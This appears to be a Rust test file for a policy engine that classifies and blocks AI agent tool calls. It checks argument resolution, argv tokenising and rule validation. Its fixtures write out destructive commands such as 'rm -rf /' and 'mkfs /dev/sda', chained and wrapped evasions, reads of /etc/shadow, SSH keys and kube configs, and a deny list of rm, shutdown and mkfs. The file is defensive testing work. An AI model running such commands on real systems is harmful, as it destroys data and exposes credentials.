    p.id = Some("MCP-FS-READ".into());
    let set = FieldProfileSet::new(vec![p]);

    let rule = Rule {
        conditions: vec![
            MatchCondition {
                target: "tool_id".to_string(),
                op: Op::Equals,
                value: json!("read_file"),
            },
            MatchCondition {
                target: "arg.path".to_string(),
                op: Op::Glob,
                value: json!("/etc/*"),
            },
        ],
        ..classify_rule_for_tool_id("read_file", "danger")
    };

    let args = json!({"path": "/etc/passwd"});
    let r = classify_tool_call(
        std::slice::from_ref(&rule),
        None,
        None,
        Some(&set), None,
        "mcp__filesystem__read_file",
        Some(&args),
    );
    assert_eq!(r.risk, "danger");
    assert_eq!(r.profile_id.as_deref(), Some("MCP-FS-READ"));
}

// ─── any_arg target ──────────────────────────────────────────────

#[test]
fn any_arg_returns_none_for_unprofiled_tool() {
    let set = FieldProfileSet::new(vec![]);
    let args = json!({"command": "rm -rf /tmp/x"});
    let got = resolve_any_canonical_arg(Some(&args), Some(&set), "weird_tool", None, None);
    assert!(got.is_none(), "unprofiled tool must return None, got: {got:?}");
}

#[test]
fn any_arg_returns_normalised_value_for_single_field_tool() {
    let set = FieldProfileSet::new(vec![fp(
        "shell_exec",
        "Bash",
        "command",
        Normalizer::Shell,
        100,
    )]);
    let args = json!({"command": "rm -rf /etc/shadow"});
    let got = resolve_any_canonical_arg(Some(&args), Some(&set), "Bash", None, None)
        .expect("profile matched")
        .join(" ");
    assert!(got.contains("rm"), "value present, got: {got}");
    assert!(got.contains("/etc/shadow"));
}

#[test]
fn any_arg_joins_multiple_canonical_fields_across_tools() {
    // Two distinct tools with distinct canonical fields (command vs path).
    // The OR-across-fields property is exercised at the rule level: one
    // rule with tool_id IN [shell_exec, read_file] + any_arg contains_any
    // ".kube/config" fires on both tools.
    let set = FieldProfileSet::new(vec![
        fp("shell_exec", "Bash", "command", Normalizer::Shell, 100),
        fp("read_file", "Read", "path", Normalizer::Path, 100),
    ]);

    // Shell call carrying the target string in `command`.
    let args = json!({"command": "cat ~/.kube/config"});
    let got = resolve_any_canonical_arg(Some(&args), Some(&set), "Bash", None, None)
        .expect("profile matched")
        .join(" ");
    assert!(got.contains(".kube/config"), "value present, got: {got}");

    // Read call carrying the target string in `path`.
    let args = json!({"path": "/home/u/.kube/config"});
    let got = resolve_any_canonical_arg(Some(&args), Some(&set), "Read", None, None)
        .expect("profile matched")
        .join(" ");
    assert!(got.contains(".kube/config"), "value present, got: {got}");
}

/// A list of paths is each of its paths, read alone: an anchored glob meets
/// the one it names wherever it stands, and a `..` in one path climbs out of
/// no other.
#[test]
fn a_list_of_paths_is_read_one_path_at_a_time() {
    let mut p = fp("read_file", "read_multiple_files", "path", Normalizer::Path, 100);
    p.wire_field = Some("paths".into());
    let set = FieldProfileSet::new(vec![p]);
    let one = |args: Value| resolve_canonical_arg(Some(&args), Some(&set), "read_multiple_files", None, None, "path");
    let any = |args: Value| resolve_any_canonical_arg(Some(&args), Some(&set), "read_multiple_files", None, None);
    let args = json!({"paths": ["/h/.ssh/id_rsa", "../../x", "/a/../etc/shadow"]});
    let want = Some(["/h/.ssh/id_rsa", "../../x", "/etc/shadow"].map(String::from).to_vec());
    assert_eq!(one(args.clone()), want);
    assert_eq!(any(args), want);
    // An element that is no string is kept as it is written, never dropped.
    assert_eq!(one(json!({"paths": [{"path": "/etc/shadow"}]})), Some(vec![r#"{"path":"/etc/shadow"}"#.to_string()]));
    // No path at all is no value, as an absent argument.
    assert_eq!(one(json!({"paths": []})), None);
    assert_eq!(any(json!({"paths": []})), None);
    // Control: one path is one form, as ever.
    assert_eq!(one(json!({"paths": "/a/../etc/shadow"})), Some(vec!["/etc/shadow".to_string()]));
}

proptest::proptest! {
    /// A list holds what its elements hold: a path rule meets it exactly when it meets one of them alone.
    /// Not claimed: anything of an element that is no string.
    #[test]
    fn a_path_rule_meets_a_list_exactly_when_it_meets_an_element(
        paths in proptest::collection::vec("(/|\\.\\./|etc/|shadow|srv/|a|\\.ssh/|\"|,){0,6}", 0..5),
    ) {
        let set = FieldProfileSet::new(vec![fp("read_file", "read", "path", Normalizer::Path, 100)]);
        for (op, value) in [(Op::Glob, "/etc/shadow*"), (Op::Regex, r"\.ssh/")] {
            let cond = MatchCondition { target: "arg.path".into(), op, value: json!(value) };
            let meets = |path: Value| {
                let args = json!({ "path": path });
                resolve_canonical_arg(Some(&args), Some(&set), "read", None, None, "path")
                    .is_some_and(|forms| forms.iter().any(|f| condition_matches(&cond, f)))
            };
            proptest::prop_assert_eq!(meets(json!(paths)), paths.iter().any(|p| meets(json!(p))), "{:?} {:?}", value, paths);
        }
    }
}

#[test]
fn any_arg_skips_fields_missing_from_arguments() {
    // A tool with two registered fields where only one is present in
    // arguments — the resolver returns the present one and doesn't
    // synthesise the missing field.
    let mut p1 = fp("send_email", "send_email", "to", Normalizer::Raw, 100);
    p1.id = Some("EMAIL-TO".into());
    let mut p2 = fp("send_email", "send_email", "subject", Normalizer::Raw, 100);
    p2.id = Some("EMAIL-SUBJECT".into());
    let set = FieldProfileSet::new(vec![p1, p2]);

    let args = json!({"to": "user@example.com"}); // no `subject`
    let got = resolve_any_canonical_arg(
        Some(&args),
        Some(&set),
        "send_email",
        None,
        None,
    )
    .expect("profile matched on `to`")
    .join(" ");
    assert!(got.contains("user@example.com"));
}

#[test]
fn any_arg_rule_matches_via_evaluator_or_across_fields() {
    // End-to-end: classify_tool_call with a `tool_id IN [...]` + `any_arg
    // contains_any [".kube/config"]` rule fires for both shell and read
    // tools — the same OR-across-fields semantics the seeds rely on.
    let set = FieldProfileSet::new(vec![
        fp("shell_exec", "Bash", "command", Normalizer::Shell, 100),
        fp("read_file", "Read", "path", Normalizer::Path, 100),
    ]);
    let rule = Rule {
        conditions: vec![
            MatchCondition {
                target: "tool_id".to_string(),
                op: Op::In,
                value: json!(["shell_exec", "read_file"]),
            },
            MatchCondition {
                target: "any_arg".to_string(),
                op: Op::ContainsAny,
                value: json!([".kube/config"]),
            },
        ],
        ..classify_rule_for_tool_id("shell_exec", "danger")
    };
    let args_sh = json!({"command": "cat ~/.kube/config"});
    let r = classify_tool_call(
        std::slice::from_ref(&rule),
        None,
        None,
        Some(&set), None,
        "Bash",
        Some(&args_sh),
    );
    assert_eq!(r.risk, "danger");
    let args_rd = json!({"path": "/home/u/.kube/config"});
    let r = classify_tool_call(
        std::slice::from_ref(&rule),
        None,
        None,
        Some(&set), None,
        "Read",
        Some(&args_rd),
    );
    assert_eq!(r.risk, "danger");
    // Same rule must NOT fire when neither field carries the needle.
    let args_other = json!({"command": "ls -la"});
    let r = classify_tool_call(
        std::slice::from_ref(&rule),
        None,
        None,
        Some(&set), None,
        "Bash",
        Some(&args_other),
    );
    assert_eq!(r.risk, "unknown");
}

// ── argv / argv[n] targets ────────────────────────────────────────────

/// Resolve an argv target against a `Bash`-shaped call, returning the
/// individual forms the evaluator will OR across.
fn argv_forms(command: &str, target: &str) -> Vec<String> {
    let set = FieldProfileSet::new(vec![fp(
        "shell_exec",
        "Bash",
        "command",
        Normalizer::Shell,
        100,
    )]);
    let args = json!({ "command": command });
    let resolver = ToolCallResolver {
        name: "Bash",
        arguments: Some(&args),
        field_profiles: Some(&set),
        app_id: None,
        mcp_server: None,
        tool_id: Some("shell_exec"),
    };
    resolver.resolve(target).unwrap_or_default()
}

#[test]
fn argv_index_resolves_the_token_at_that_position() {
    assert_eq!(argv_forms("rm -rf /tmp/x", "argv[0]"), vec!["rm"]);
    assert_eq!(argv_forms("rm -rf /tmp/x", "argv[1]"), vec!["-rf"]);
    // Past the end of the command: nothing to match, condition fails.
    assert!(argv_forms("rm", "argv[5]").is_empty());
}

#[test]
fn argv_bare_target_lists_every_token() {
    let mut forms = argv_forms("rm -rf /tmp/x", "argv");
    forms.sort();
    assert_eq!(forms, vec!["-rf", "/tmp/x", "rm"]);
}

/// The point of the target: naming the command must not be dodgeable by
/// chaining another one in front of it or wrapping it.
#[test]
fn argv_index_zero_covers_chained_and_wrapped_commands() {
    for command in [
        "rm -rf /",
        "echo hi; rm -rf /",
        "echo hi && rm -rf /",
        "cat f | rm -rf /",
        "sudo rm -rf /",
        "sudo -u root rm -rf /",
        "env FOO=1 rm -rf /",
        "bash -c 'rm -rf /'",
        "echo hi; sudo bash -c 'rm -rf /'",
    ] {
        assert!(
            argv_forms(command, "argv[0]").contains(&"rm".to_string()),
            "argv[0] missed the command in: {command}"
        );
    }
}

/// argv is a property of a command line, so it reads only fields a profile
/// declared as `shell`. A tool with none resolves to nothing rather than
/// tokenising something that was never a command.
#[test]
fn argv_is_none_without_a_shell_normalised_field() {
    let set = FieldProfileSet::new(vec![fp(
        "read_file",
        "Read",
        "path",
        Normalizer::Path,
        100,
    )]);
    let args = json!({ "path": "/etc/passwd" });
    let resolver = ToolCallResolver {
        name: "Read",
        arguments: Some(&args),
        field_profiles: Some(&set),
        app_id: None,
        mcp_server: None,
        tool_id: Some("read_file"),
    };
    assert_eq!(resolver.resolve("argv[0]"), None);
    assert_eq!(resolver.resolve("argv"), None);
}

/// End to end through the evaluator: the documented shape of the target.
#[test]
fn argv_index_zero_in_list_blocks_the_named_commands() {
    let set = FieldProfileSet::new(vec![fp(
        "shell_exec",
        "Bash",
        "command",
        Normalizer::Shell,
        100,
    )]);
    let rule = Rule {
        conditions: vec![MatchCondition {
            target: "argv[0]".to_string(),
            op: Op::In,
            value: json!(["rm", "shutdown", "mkfs"]),
        }],
        ..classify_rule_for_tool_id("shell_exec", "danger")
    };
    for command in ["rm -rf /", "echo ok; sudo rm -rf /", "mkfs /dev/sda"] {
        let args = json!({ "command": command });
        let r = classify_tool_call(
            std::slice::from_ref(&rule),
            None,
            None,
            Some(&set), None,
            "Bash",
            Some(&args),
        );
        assert_eq!(r.risk, "danger", "rule did not fire for: {command}");
    }
    // A command merely mentioning one of the names is not one of them —
    // this is what an exact token match buys over a substring scan. The
    // same exactness is the target's sharp edge: `mkfs.ext4` is a
    // different token from `mkfs`, so covering a family needs a glob.
    for command in [
        "ls -la /tmp/rm",
        "echo rm",
        "git rm --cached f",
        "mkfs.ext4 /dev/sda",
    ] {
        let args = json!({ "command": command });
        let r = classify_tool_call(
            std::slice::from_ref(&rule),
            None,
            None,
            Some(&set), None,
            "Bash",
            Some(&args),
        );
        assert_eq!(r.risk, "unknown", "false positive for: {command}");
    }
    // …and a glob on the same target is how a family is covered.
    let family = Rule {
        conditions: vec![MatchCondition {
            target: "argv[0]".to_string(),
            op: Op::Glob,
            value: json!("mkfs*"),
        }],
        ..classify_rule_for_tool_id("shell_exec", "danger")
    };
    let args = json!({ "command": "mkfs.ext4 /dev/sda" });
    let r = classify_tool_call(
        std::slice::from_ref(&family),
        None,
        None,
        Some(&set), None,
        "Bash",
        Some(&args),
    );
    assert_eq!(r.risk, "danger");
}

#[test]
fn validate_accepts_argv_targets_and_their_exact_match_ops() {
    let mk = |phase: Phase, scope: Scope, target: &str, op: Op| Rule {
        conditions: vec![MatchCondition {
            target: target.to_string(),
            op,
            value: json!(["needle"]),
        }],
        phase,
        scope,
        ..classify_rule_for_tool_id("shell_exec", "caution")
    };
    for (scope, phase) in [
        (Scope::ToolCalls, Phase::Response),
        (Scope::ToolResults, Phase::Request),
    ] {
        for target in ["argv", "argv[0]", "argv[12]"] {
            let mut r = mk(phase, scope, target, Op::In);
            r.conditions[0].value = json!(["rm"]);
            r.action = RuleAction::Classify;
            assert!(
                validate(&r).is_ok(),
                "{target} rejected on {scope:?}: {:?}",
                validate(&r)
            );
        }
        // Every other op stays available — a token is still a string.
        let mut g = mk(phase, scope, "argv[0]", Op::Glob);
        g.conditions[0].value = json!("*sh");
        g.action = RuleAction::Classify;
        assert!(validate(&g).is_ok(), "glob rejected: {:?}", validate(&g));
    }
}

#[test]
fn validate_rejects_malformed_argv_indices_and_foreign_scopes() {
    let mk = |phase: Phase, scope: Scope, target: &str, op: Op| Rule {
        conditions: vec![MatchCondition {
            target: target.to_string(),
            op,
            value: json!(["needle"]),
        }],
        phase,
        scope,
        ..classify_rule_for_tool_id("shell_exec", "caution")
    };
    for target in ["argv[]", "argv[-1]", "argv[abc]", "argv[0x2]", "argv[ 0 ]"] {
        let mut r = mk(Phase::Response, Scope::ToolCalls, target, Op::In);
        r.conditions[0].value = json!(["rm"]);
        assert_matches!(
            validate(&r),
            Err(ValidationError::InvalidTarget { .. }),
            "{target} should not be a valid target"
        );
    }
    // An index too large for `usize` is malformed, not a silent no-match.
    let mut overflow = mk(
        Phase::Response,
        Scope::ToolCalls,
        "argv[99999999999999999999999]",
        Op::In,
    );
    overflow.conditions[0].value = json!(["rm"]);
    assert_matches!(
        validate(&overflow),
        Err(ValidationError::InvalidTarget { .. })
    );
    // argv is a tool-argument axis; the resource and prompt scopes have no
    // command line to tokenise.
    let mut foreign = mk(Phase::Request, Scope::PromptInvocations, "argv[0]", Op::In);
    foreign.conditions[0].value = json!(["rm"]);
    assert_matches!(
        validate(&foreign),
        Err(ValidationError::InvalidTarget { .. })
    );
}

#[test]
fn any_arg_higher_tier_shadows_generic_for_same_field() {
    // Both a generic and an mcp-scoped profile register `field=path` for
    // the same tool. The mcp-tier profile must win for `any_arg`.
    let mut generic = fp("read_file", "read_file", "path", Normalizer::Path, 100);
    generic.id = Some("GEN-READ".into());
    let mut mcp = fp("read_file", "read_file", "path", Normalizer::Path, 100);
    mcp.id = Some("MCP-FS-READ".into());
    mcp.mcp_server = Some("filesystem".into());
    let set = FieldProfileSet::new(vec![generic, mcp]);
    let matches = set.lookup_all_fields("read_file", None, Some("filesystem"));
    assert_eq!(matches.len(), 1, "one canonical field, one match");
    assert_eq!(matches[0].0, "path");
    assert_eq!(matches[0].1.profile_id, Some("MCP-FS-READ"));
}

#[test]
fn validate_any_arg_target_accepted_for_tool_calls_and_results() {
    // `(phase, scope)` is constrained by the action matrix: `tool_calls`
    // ships on `response`, `tool_results` ships on `request`. Pick the
    // valid phase per scope so we exercise the target-validation path,
    // not the scope×action path.
    let mk = |phase: Phase, scope: Scope, target: &str, op: Op| Rule {
        conditions: vec![MatchCondition {
            target: target.to_string(),
            op,
            value: json!(["needle"]),
        }],
        phase,
        scope,
        ..classify_rule_for_tool_id("shell_exec", "caution")
    };
    // contains_any on any_arg in both scopes — valid.
    assert!(
        validate(&mk(Phase::Response, Scope::ToolCalls, "any_arg", Op::ContainsAny))
            .is_ok()
    );
    assert!(
        validate(&mk(Phase::Request, Scope::ToolResults, "any_arg", Op::ContainsAny))
            .is_ok()
    );
    // equals / in on any_arg — rejected (reserved for canonical ids).
    let mut r = mk(Phase::Response, Scope::ToolCalls, "any_arg", Op::Equals);
    r.conditions[0].value = json!("x");
    assert_matches!(
        validate(&r),
        Err(ValidationError::InvalidOpForTarget { .. })
    );
    let r = mk(Phase::Response, Scope::ToolCalls, "any_arg", Op::In);
    assert_matches!(
        validate(&r),
        Err(ValidationError::InvalidOpForTarget { .. })
    );
    // any_arg in tool_definitions / resource_reads / prompt_invocations — rejected.
    assert_matches!(
        validate(&mk(
            Phase::Request,
            Scope::ToolDefinitions,
            "any_arg",
            Op::ContainsAny
        )),
        Err(ValidationError::InvalidTarget { .. })
    );
    assert_matches!(
        validate(&mk(
            Phase::Request,
            Scope::ResourceReads,
            "any_arg",
            Op::ContainsAny
        )),
        Err(ValidationError::InvalidTarget { .. })
    );
    assert_matches!(
        validate(&mk(
            Phase::Request,
            Scope::PromptInvocations,
            "any_arg",
            Op::ContainsAny
        )),
        Err(ValidationError::InvalidTarget { .. })
    );
}

#[test]
fn validate_legacy_args_target_rejected() {
    // Stage D: the raw-JSON `args` escape hatch is gone. Any rule still
    // carrying `target: "args"` (e.g. a seed not yet migrated, an
    // operator-saved custom rule, or a stale agent suggestion) must be
    // rejected at validation time so it surfaces as an explicit
    // upgrade-required error rather than silently never matching.
    let rule = Rule {
        conditions: vec![MatchCondition {
            target: "args".to_string(),
            op: Op::ContainsAny,
            value: json!(["secret"]),
        }],
        ..classify_rule_for_tool_id("shell_exec", "caution")
    };
    assert_matches!(
        validate(&rule),
        Err(ValidationError::InvalidTarget { .. })
    );
}

// ── Decision table ──────────────────────────────────────────────────
//
// The two matrices in this module's own doc comment are the specification;
// what follows walks them cell by cell. `#[test]` and not `proptest`
// deliberately: phase, scope, action and target are finite closed sets, so
// the table IS the whole input space and a generator could only sample it.
//
// The `every_*` helpers each hold a `match` over the values they list. It
// is not a check on the data — it is what makes a new enum variant fail to
// COMPILE here, rather than silently leave a row of the matrix untested.

fn every_phase() -> Vec<Phase> {
    let all = vec![Phase::Request, Phase::Response];
    for p in &all {
        match p {
            Phase::Request | Phase::Response => (),
        }
    }
    all
}

fn every_scope() -> Vec<Scope> {
    let all = vec![
        Scope::ToolDefinitions,
        Scope::ToolResults,
        Scope::ToolCalls,
        Scope::ResourceReads,
        Scope::PromptInvocations,
        Scope::AgentCalls,
    ];
    for s in &all {
        match s {
            Scope::ToolDefinitions
            | Scope::ToolResults
            | Scope::ToolCalls
            | Scope::ResourceReads
            | Scope::PromptInvocations
            | Scope::AgentCalls => (),
        }
    }
    all
}

fn every_action_kind() -> Vec<ActionKind> {
    let all = vec![
        ActionKind::Classify,
        ActionKind::Block,
        ActionKind::Ask,
        ActionKind::Replace,
        ActionKind::Substitute,
        ActionKind::InterceptOnly,
    ];
    for a in &all {
        match a {
            ActionKind::Classify
            | ActionKind::Block
            | ActionKind::Ask
            | ActionKind::Replace
            | ActionKind::Substitute
            | ActionKind::InterceptOnly => (),
        }
    }
    all
}

/// Every (phase, scope, action) triple, against the matrix in the module
/// docs. A pair absent from the table permits NOTHING — which is why the
/// walk covers every cell rather than only the ones listed.
#[test]
fn the_phase_scope_action_matrix_is_the_documented_one() {
    use ActionKind::*;
    let allowed: &[(Phase, Scope, &[ActionKind])] = &[
        (
            Phase::Request,
            Scope::ToolDefinitions,
            &[Classify, Block, Substitute, InterceptOnly],
        ),
        (Phase::Request, Scope::ToolResults, &[Classify, Replace]),
        (Phase::Response, Scope::ToolCalls, &[Classify, Block, Ask, Replace]),
        (Phase::Request, Scope::ResourceReads, &[Classify, Block, Replace]),
        (Phase::Response, Scope::ResourceReads, &[Classify, Replace]),
        (
            Phase::Request,
            Scope::PromptInvocations,
            &[Classify, Block, Replace],
        ),
        (Phase::Request, Scope::AgentCalls, &[Classify, Block, Replace]),
        (Phase::Response, Scope::AgentCalls, &[Classify, Replace]),
    ];
    for phase in every_phase() {
        for scope in every_scope() {
            let permitted: &[ActionKind] = allowed
                .iter()
                .find(|(p, s, _)| *p == phase && *s == scope)
                .map(|(_, _, a)| *a)
                .unwrap_or(&[]);
            for action in every_action_kind() {
                let expected = permitted.contains(&action);
                assert_eq!(
                    scope_allows_action(phase, scope, action),
                    expected,
                    "({phase:?}, {scope:?}, {action:?}) should be {}",
                    if expected { "allowed" } else { "refused" }
                );
            }
        }
    }
}

/// An editor is offered every combination that is taken: a phase, scope,
/// action or operator added to the engine and not to the choices fails here.
#[test]
fn the_choices_offered_are_all_that_validate_takes() {
    let choices = rule_choices();
    for phase in every_phase() {
        for scope in every_scope() {
            let here = choices.iter().find(|c| (c.phase, c.scope) == (phase, scope));
            for action in every_action_kind() {
                let offered = here.is_some_and(|c| c.actions.contains(&action));
                assert_eq!(offered, scope_allows_action(phase, scope, action), "{phase:?} {scope:?} {action:?}");
            }
            for t in here.into_iter().flat_map(|c| &c.targets) {
                let one = t.target.replace("<field>", "path").replace("<n>", "2");
                assert!(scope_allows_target(scope, &one), "{scope:?} {one}");
                for op in every_op() {
                    assert_eq!(t.ops.contains(&op), target_allows_op(&one, op), "{one} {op:?}");
                }
            }
        }
    }
    let calls = choices.iter().find(|c| c.scope == Scope::ToolCalls).expect("tool calls have rules");
    let names: Vec<_> = calls.targets.iter().map(|t| t.target.as_str()).collect();
    assert_eq!(names, ["tool_id", "any_arg", "arg.<field>", "argv", "argv[<n>]", "command"]);
    assert_eq!(calls.actions[0], ActionKind::Classify);
}

/// Every (scope, target) pair. Each scope is walked against the FULL target
/// vocabulary, not only its own row: a row is pinned only when its refusals
/// are pinned too, and every target here is legal in some other scope.
#[test]
fn the_scope_target_matrix_is_the_documented_one() {
    let every_target = [
        "tool_id",
        "any_arg",
        "content",
        "resource_id",
        "uri",
        "prompt_id",
        "data",
        "arg.path",
        "argv",
        "argv[0]",
        "command",
        // Refused in EVERY scope, and named here so it stays that way: `args` is a
        // retired spelling of `any_arg`, and a rule carrying it must not validate.
        "args",
        // Refused in EVERY scope, like `args`: the documented target is `arg.<f>`,
        // and the bare prefix resolves to the empty field name — a rule that stores,
        // displays, and never matches. Named here so the refusal cannot regress into
        // dead config an operator believes is a guard.
        "arg.",
    ];
    let allowed: &[(Scope, &[&str])] = &[
        (Scope::ToolDefinitions, &["tool_id"]),
        (
            Scope::ToolResults,
            &["tool_id", "any_arg", "content", "arg.path", "argv", "argv[0]", "command"],
        ),
        (
            Scope::ToolCalls,
            &["tool_id", "any_arg", "arg.path", "argv", "argv[0]", "command"],
        ),
        (
            Scope::ResourceReads,
            &["resource_id", "uri", "content", "arg.path"],
        ),
        (Scope::PromptInvocations, &["prompt_id", "arg.path"]),
        (Scope::AgentCalls, &["content", "data"]),
    ];
    for scope in every_scope() {
        let permitted: &[&str] = allowed
            .iter()
            .find(|(s, _)| *s == scope)
            .map(|(_, t)| *t)
            .unwrap_or(&[]);
        for target in every_target {
            assert_eq!(
                scope_allows_target(scope, target),
                permitted.contains(&target),
                "{scope:?} × {target}"
            );
        }
    }
}

/// `argv[+1]` is the case that separates the two halves of the guard: the
/// index is non-empty and not all decimal, yet `usize::from_str` accepts a
/// leading `+`. Reading it as an index would let two spellings address one
/// token, so it is not an argv target at all.
#[test]
fn parse_argv_target_reads_only_plain_decimal_indices() {
    assert_eq!(parse_argv_target("argv"), Some(None));
    assert_eq!(parse_argv_target("argv[0]"), Some(Some(0)));
    assert_eq!(parse_argv_target("argv[12]"), Some(Some(12)));
    for malformed in [
        "argv[+1]",
        "argv[]",
        "argv[-1]",
        "argv[0x2]",
        "argv[ 1]",
        "argv[1",
        "argv0]",
        "argvv",
        "arg.v",
        "",
    ] {
        assert_eq!(parse_argv_target(malformed), None, "{malformed}");
    }
    assert_eq!(parse_argv_target("argv[99999999999999999999999999]"), None);
}

/// Each resolver is the only thing standing between a rule's target string
/// and the value it matches against, so a wrong arm is not a wrong answer —
/// it is a rule that silently never fires. Every scope's row is walked, and
/// so are the targets it must NOT answer.
#[test]
fn a_tool_result_resolves_every_target_its_scope_names() {
    let set = FieldProfileSet::new(vec![fp(
        "shell_exec",
        "Bash",
        "command",
        Normalizer::Shell,
        100,
    )]);
    let args = json!({"command": "rm  -rf  /"});
    let r = ToolResultResolver {
        name: "Bash",
        arguments: Some(&args),
        content: "exit status 0",
        field_profiles: Some(&set),
        app_id: None,
        mcp_server: None,
        tool_id: Some("shell_exec"),
    };
    assert_eq!(sole_form(r.resolve("tool_id")).as_deref(), Some("shell_exec"));
    assert_eq!(sole_form(r.resolve("content")).as_deref(), Some("exit status 0"));
    assert_eq!(sole_form(r.resolve("arg.command")).as_deref(), Some("rm -rf /"));
    assert_eq!(sole_form(r.resolve("any_arg")).as_deref(), Some("rm -rf /"));
    assert_eq!(sole_form(r.resolve("argv[0]")).as_deref(), Some("rm"));
    // `arg.` is a prefix guard, and it is what keeps `argv[0]` on the argv
    // arm and `arg.command` off it. A field the arguments don't carry, and
    // a target that merely looks similar, both resolve to nothing.
    assert_eq!(r.resolve("arg.absent"), None);
    assert_eq!(r.resolve("argument.command"), None);
    assert_eq!(r.resolve("resource_id"), None);
    assert_eq!(r.resolve("nonsense"), None);
    assert_eq!(r.resolve("arg"), None);
    assert_eq!(r.resolve("arg."), None);
}

#[test]
fn a_resource_read_resolves_every_target_its_scope_names() {
    let set = FieldProfileSet::new(vec![fp(
        "db_row",
        "postgres://*",
        "table",
        Normalizer::Raw,
        100,
    )]);
    let args = json!({"table": "customers"});
    let response_phase = ResourceReadResolver {
        resource_id: Some("db_row"),
        uri: "postgres://prod/customers",
        arguments: Some(&args),
        content: "id,name\n1,ada",
        field_profiles: Some(&set),
        app_id: None,
        mcp_server: None,
    };
    assert_eq!(
        sole_form(response_phase.resolve("resource_id")).as_deref(),
        Some("db_row")
    );
    assert_eq!(
        sole_form(response_phase.resolve("uri")).as_deref(),
        Some("postgres://prod/customers")
    );
    assert_eq!(
        sole_form(response_phase.resolve("content")).as_deref(),
        Some("id,name\n1,ada")
    );
    assert_eq!(sole_form(response_phase.resolve("arg.table")).as_deref(), Some("customers"));
    assert_eq!(response_phase.resolve("tool_id"), None);
    assert_eq!(response_phase.resolve("nonsense"), None);
    // `arg` is the prefix without its dot, and it is SHORTER than the prefix — the
    // boundary a guard that stopped discriminating would read straight past.
    assert_eq!(response_phase.resolve("arg"), None);
    assert_eq!(response_phase.resolve("arg."), None);

    // Request phase carries no body, and `content` must then resolve to
    // NOTHING rather than to the empty string — a `content` rule that fired
    // request-side would match every read before anything was read.
    let request_phase = ResourceReadResolver {
        content: "",
        ..response_phase
    };
    assert_eq!(request_phase.resolve("content"), None);
    assert_eq!(sole_form(request_phase.resolve("uri")).as_deref(), Some("postgres://prod/customers"));
}

#[test]
fn a_prompt_invocation_resolves_every_target_its_scope_names() {
    let set = FieldProfileSet::new(vec![fp(
        "coding_rules",
        "house_style",
        "language",
        Normalizer::Raw,
        100,
    )]);
    let args = json!({"language": "rust"});
    let r = PromptInvocationResolver {
        prompt_id: Some("coding_rules"),
        name: "house_style",
        arguments: Some(&args),
        field_profiles: Some(&set),
        app_id: None,
        mcp_server: None,
    };
    assert_eq!(sole_form(r.resolve("prompt_id")).as_deref(), Some("coding_rules"));
    assert_eq!(sole_form(r.resolve("arg.language")).as_deref(), Some("rust"));
    assert_eq!(r.resolve("arg.absent"), None);
    assert_eq!(r.resolve("content"), None);
    assert_eq!(r.resolve("tool_id"), None);
    assert_eq!(r.resolve("nonsense"), None);
    assert_eq!(r.resolve("arg"), None);
    assert_eq!(r.resolve("arg."), None);
}

/// An A2A call names no tool and carries no arguments, so its resolver has
/// exactly two answers — and an empty one is still an answer: a rule
/// targeting the part the message did not carry must evaluate against the
/// empty string, not fall through to some other target.
#[test]
fn an_agent_call_resolves_content_and_data_and_nothing_else() {
    let r = AgentCallResolver {
        content: "summarise the incident",
        data: r#"{"ticket":42}"#,
    };
    assert_eq!(sole_form(r.resolve("content")).as_deref(), Some("summarise the incident"));
    assert_eq!(sole_form(r.resolve("data")).as_deref(), Some(r#"{"ticket":42}"#));
    assert_eq!(r.resolve("tool_id"), None);
    assert_eq!(r.resolve("arg.anything"), None);
    assert_eq!(r.resolve("nonsense"), None);

    // A message with no structured parts still ANSWERS on `data` — with the
    // empty string. `None` would make the condition fail for a different
    // reason than "the data did not match", which is the distinction a
    // `drop`-on-no-match rule turns on. Note this is the OPPOSITE of
    // `resource_reads`, where an empty `content` resolves to `None` so that a
    // content rule cannot fire request-side, before anything has been read.
    // Same target name, two scopes, two deliberate answers.
    let text_only = AgentCallResolver {
        content: "hello",
        data: "",
    };
    assert_eq!(sole_form(text_only.resolve("data")).as_deref(), Some(""));
}

/// The word-boundary scan, at both edges and at the length boundary. The
/// needle-longer-than-haystack guard is not an optimisation: the loop below
/// it computes `h.len() - n.len()`, which underflows without it.
#[test]
fn contains_word_anchors_at_both_edges_and_refuses_an_oversized_needle() {
    // Boundary: a needle exactly as long as the haystack is the whole word.
    assert!(contains_word("reboot", "reboot"));
    // Both edges, one at a time.
    assert!(contains_word("reboot now", "reboot"));
    assert!(contains_word("sudo reboot", "reboot"));
    assert!(contains_word("sudo reboot now", "reboot"));
    // Word characters on either side are not boundaries.
    assert!(!contains_word("rebooted", "reboot"));
    assert!(!contains_word("prereboot", "reboot"));
    assert!(!contains_word("reboot_now", "reboot"));
    // Non-word characters are.
    assert!(contains_word("reboot;now", "reboot"));
    assert!(contains_word("--reboot", "reboot"));
    // Neither degenerate input may reach the loop.
    assert!(!contains_word("ab", "abcd"));
    assert!(!contains_word("", "abcd"));
    assert!(!contains_word("abc", ""));
    assert!(!contains_word("", ""));
}

fn every_op() -> Vec<Op> {
    let all = vec![
        Op::Glob,
        Op::ContainsAny,
        Op::ContainsWordAny,
        Op::Regex,
        Op::Equals,
        Op::In,
        Op::Detector,
    ];
    for o in &all {
        match o {
            Op::Glob
            | Op::ContainsAny
            | Op::ContainsWordAny
            | Op::Regex
            | Op::Equals
            | Op::In
            | Op::Detector => (),
        }
    }
    all
}

/// A rule that acts only outside the sandbox blocks, and does nothing else:
/// every other action is refused, and each is accepted without the flag.
#[test]
fn a_rule_for_outside_the_sandbox_only_blocks() {
    let rule = |scope: &str, phase: &str, action: Value, outside: bool| -> Rule {
        serde_json::from_value(serde_json::json!({
            "id": "T-1", "risk": "danger", "phase": phase, "scope": scope, "match": [],
            "action": action, "outside_sandbox_only": outside,
        }))
        .expect("rule")
    };
    let tool = serde_json::json!({"name": "t", "parameters": {}});
    let web = serde_json::json!({"type": "web_executor", "kind": "search"});
    for (scope, phase, action) in [
        ("tool_calls", "response", serde_json::json!({"kind": "classify"})),
        ("tool_calls", "response", serde_json::json!({"kind": "ask"})),
        ("tool_calls", "response", serde_json::json!({"kind": "replace", "with": "x"})),
        ("tool_definitions", "request", serde_json::json!({"kind": "substitute", "with": tool, "intercept": web})),
        ("tool_definitions", "request", serde_json::json!({"kind": "intercept_only", "handler": web})),
    ] {
        assert!(validate(&rule(scope, phase, action.clone(), false)).is_ok(), "{action}");
        assert!(
            matches!(
                validate(&rule(scope, phase, action.clone(), true)),
                Err(ValidationError::OutsideSandboxOnlyNeedsBlock { .. })
            ),
            "{action}"
        );
    }
    assert!(validate(&rule("tool_calls", "response", serde_json::json!({"kind": "block"}), true)).is_ok());
}

